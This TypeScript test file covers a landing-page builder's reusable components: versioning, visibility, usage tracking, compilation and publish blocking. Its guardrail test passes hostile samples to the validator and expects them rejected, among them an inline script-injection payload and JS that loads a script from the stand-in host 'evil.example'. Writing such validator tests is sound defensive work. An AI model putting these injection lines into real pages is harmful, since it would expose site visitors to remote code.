/**
 * 落地页组件是资产（docs/superpowers/specs/2026-11-18-official-modules-design.md §16）：
 * 组件资产的建 / 改（版本）/ 护栏，按调用者可见性给编辑器目录，引用关系重算，编译时按当时内容展开，缺的组件与没发布的 Kumi 表单阻止发布，彻底删除清引用。
 */
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { setupTestDb, teardownTestDb, countRows, findRows } from "./helpers/db.ts";
import { startApp } from "./helpers/scripted-model.ts";

await setupTestDb("landing-pages-components");
await import("../server/assets/hooks");
const app = await startApp();
const { applyOps } = await import("../server/landing-pages/ops.ts");
const { core } = await import("../server/landing-pages/core.ts");
const { saveComponent, FORM_COMPONENT_ID } = await import("../server/landing-pages/components.ts");
const { purgeAsset } = await import("../server/assets/repo.ts");
import type { Context } from "../server/store";

after(async () => {
  await app.close();
  await teardownTestDb();
});

const boot = (await app.request("/bootstrap")).body;
const ws: string = boot.workspace.id;
const owner: Context = { workspaceId: ws, userId: boot.user.id, role: "owner" };

const COMPONENT = { name: "价格卡", html: '<div class="price-card"><strong>¥199</strong></div>', css: ".price-card{padding:16px;border:1px solid #ddd}", js: "document.querySelectorAll('.price-card').forEach(function(el){el.dataset.ready='1'})", settings: [{ id: "plan", type: "text", default: "basic" }] };

async function newPage(as?: { cookie: string }) {
  const r = await app.request("/landing-pages", "POST", { name: "组件页" }, as);
  assert.equal(r.status, 200, r.text);
  const container = core.parse(r.body.draft).querySelector('[data-pt-type="container"]')!.getAttribute("data-pt-id")!;
  return { id: r.body.id as string, draft: r.body.draft as string, rev: r.body.draftRev as number, container };
}

/** 草稿里插一个库组件壳 */
async function withShell(p: Awaited<ReturnType<typeof newPage>>, componentId: string, settings: Record<string, unknown> = {}, as?: { cookie: string }) {
  const attr = JSON.stringify(settings).replace(/&/g, "&amp;").replace(/"/g, "&quot;");
  const r = applyOps(p.draft, [{ op: "insert", parentId: p.container, index: 0, html: `<div data-pt-component="lib" data-pt-component-id="${componentId}" data-pt-component-settings="${attr}"></div>` }]);
  assert.ok(r.ok, JSON.stringify(r));
  const s = await app.request(`/landing-pages/${p.id}/draft`, "PUT", { baseRev: p.rev, source: (r as any).source }, as);
  assert.equal(s.status, 200, s.text);
  return s.body.rev as number;
}

test("component asset: create, update keeps versions, guards", async () => {
  const c = await app.request("/lp-components", "POST", COMPONENT);
  assert.equal(c.status, 200, c.text);
  assert.match(c.body.id, /^lp_component_/);
  const row = (await findRows("assets", { id: c.body.id }))[0];
  assert.equal(row.kind, "lp_component");
  assert.equal(row.visibility, "private");
  assert.equal(await countRows("lp_components", { id: c.body.id }), 1);
  const u = await app.request(`/lp-components/${c.body.id}`, "PUT", { ...COMPONENT, html: '<div class="price-card"><strong>¥99</strong></div>' });
  assert.equal(u.status, 200, u.text);
  assert.ok((await countRows("asset_versions", { assetId: c.body.id })) >= 1, "改组件留版本");
  const g = await app.request(`/lp-components/${c.body.id}`);
  assert.match(g.body.html, /¥99/);
  const list = await app.request("/lp-components?q=价格");
  assert.ok(list.body.components.some((x: any) => x.id === c.body.id));
  // 护栏：html 里的脚本、外部脚本、多个根、坏设置项
  for (const bad of [
    { ...COMPONENT, html: '<div onclick="x()">a</div>' },
    { ...COMPONENT, html: "<div>a</div><script>alert(1)</script>" },
    { ...COMPONENT, html: "<div>a</div><div>b</div>" },
    { ...COMPONENT, js: "var s=document.createElement('script');s.src='https://evil.example/x.js'" },
    { ...COMPONENT, settings: [{ id: "onload", type: "text", default: "" }] },
    { ...COMPONENT, settings: [{ id: "size", type: "enum", values: ["s"], default: "m" }] },
  ]) {
    const r = await app.request("/lp-components", "POST", bad);
    assert.equal(r.status, 400, JSON.stringify(bad));
    assert.equal(r.body.code, "invalid_component");
  }
});

test("catalog follows the caller's visibility", async () => {
  const comp = await saveComponent(owner, COMPONENT);
  const member = await app.addMember("editor");
  const p = await newPage(member);
  const r = await app.request(`/landing-pages/${p.id}/components?ids=${comp.id},nope,${FORM_COMPONENT_ID}`, "GET", undefined, member);
  assert.equal(r.status, 200, r.text);
  assert.deepEqual(r.body.missing.sort(), [comp.id, "nope"].sort(), "别人的私有组件算 missing");
  assert.ok(r.body.entries[FORM_COMPONENT_ID], "内置的 Kumi 表单总在");
  assert.equal((await app.request(`/assets/${comp.id}/sharing`, "PUT", { visibility: "view" })).status, 200);
  const r2 = await app.request(`/landing-pages/${p.id}/components?ids=${comp.id}`, "GET", undefined, member);
  assert.deepEqual(r2.body.missing, []);
  assert.deepEqual(r2.body.entries[comp.id], { id: comp.id, settings: COMPONENT.settings, html: COMPONENT.html, css: COMPONENT.css, js: COMPONENT.js });
});

test("usage recomputed on save and listed on the component", async () => {
  const comp = await saveComponent(owner, COMPONENT);
  const p = await newPage();
  const rev = await withShell(p, comp.id, { plan: "pro" });
  assert.deepEqual((await findRows("landing_page_components", { pageId: p.id })).map((r: any) => r.componentId), [comp.id]);
  const g = await app.request(`/lp-components/${comp.id}`);
  assert.deepEqual(g.body.usedBy, [{ id: p.id, name: "组件页" }]);
  // 删掉壳再存：引用没了
  const s = await app.request(`/landing-pages/${p.id}/draft`, "PUT", { baseRev: rev, source: p.draft });
  assert.equal(s.status, 200);
  assert.equal(await countRows("landing_page_components", { pageId: p.id }), 0);
});

test("compile expands components at their current version; missing blocks publish", async () => {
  const comp = await saveComponent(owner, COMPONENT);
  const p = await newPage();
  await withShell(p, comp.id, { plan: "pro" });
  const pub = await app.request(`/landing-pages/${p.id}/publish`, "POST", {});
  assert.equal(pub.status, 200, pub.text);
  const v1 = await app.request(`/landing-pages/${p.id}/versions/1/html`);
  assert.match(v1.body.html, /class="price-card" plan="pro"/);
  assert.match(v1.body.html, /\.price-card\{padding:16px/);
  assert.match(v1.body.html, /dataset\.ready/);
  // 之后改组件：已发布的那一版不变；重新发布才更新（出新版本）
  await saveComponent(owner, { ...COMPONENT, id: comp.id, html: '<div class="price-card"><strong>¥9</strong></div>' });
  assert.match((await app.request(`/landing-pages/${p.id}/versions/1/html`)).body.html, /¥199/);
  const again = await app.request(`/landing-pages/${p.id}/publish`, "POST", {});
  assert.equal(again.status, 200, again.text);
  assert.equal(again.body.version, 2);
  assert.match((await app.request(`/landing-pages/${p.id}/versions/2/html`)).body.html, /¥9/);
  // 组件被彻底删除：引用记录清掉；页面检查与发布报组件找不到
  await purgeAsset(owner, comp.id);
  assert.equal(await countRows("landing_page_components", { componentId: comp.id }), 0);
  assert.equal(await countRows("lp_components", { id: comp.id }), 0);
  const check = await app.request(`/landing-pages/${p.id}/check`);
  assert.deepEqual(check.body.blocking.map((b: any) => b.rule), ["COMPONENT_MISSING"]);
  const blocked = await app.request(`/landing-pages/${p.id}/publish`, "POST", {});
  assert.equal(blocked.status, 409);
  assert.equal(blocked.body.code, "lp_publish_blocked");
});

test("kumi form component embeds a published form, blocks otherwise", async () => {
  const f = await app.request("/forms", "POST", { name: "报名表" });
  assert.equal(f.status, 200, f.text);
  const p = await newPage();
  await withShell(p, FORM_COMPONENT_ID, { form: f.body.id });
  assert.deepEqual((await findRows("landing_page_components", { pageId: p.id })).map((r: any) => r.componentId), [f.body.id], "表单也记进引用");
  const blocked = await app.request(`/landing-pages/${p.id}/publish`, "POST", {});
  assert.equal(blocked.status, 409);
  assert.equal(blocked.body.details.blocking[0].rule, "FORM_NOT_PUBLISHED");
  assert.equal(blocked.body.details.blocking[0].text, "表单还没发布");
  // 表单的草稿默认有一题空白题目：先发布表单（不合格时按真实问题修）
  const fp = await app.request(`/forms/${f.body.id}/publish`, "POST", {});
  if (fp.status !== 200) {
    const { createBlankForm, createQuestion, createStep, createEnding } = await import("../shared/forms/form.ts");
    const def = createBlankForm("zh-CN", "报名表");
    const s1 = createStep(1);
    s1.items.push(createQuestion("text", "name"));
    def.steps = [s1];
    def.endings = [createEnding()];
    const cur = await app.request(`/forms/${f.body.id}`);
    assert.equal((await app.request(`/forms/${f.body.id}/draft`, "PUT", { baseRev: cur.body.draftRev, def })).status, 200);
    assert.equal((await app.request(`/forms/${f.body.id}/publish`, "POST", {})).status, 200);
  }
  const code = (await app.request(`/forms/${f.body.id}`)).body.code;
  const pub = await app.request(`/landing-pages/${p.id}/publish`, "POST", {});
  assert.equal(pub.status, 200, pub.text);
  const html = (await app.request(`/landing-pages/${p.id}/versions/${pub.body.version}/html`)).body.html as string;
  assert.ok(html.includes(`data-form="${code}"`), "容器带上表单公开码");
  assert.match(html, /\/f\/embed\.js/);
});
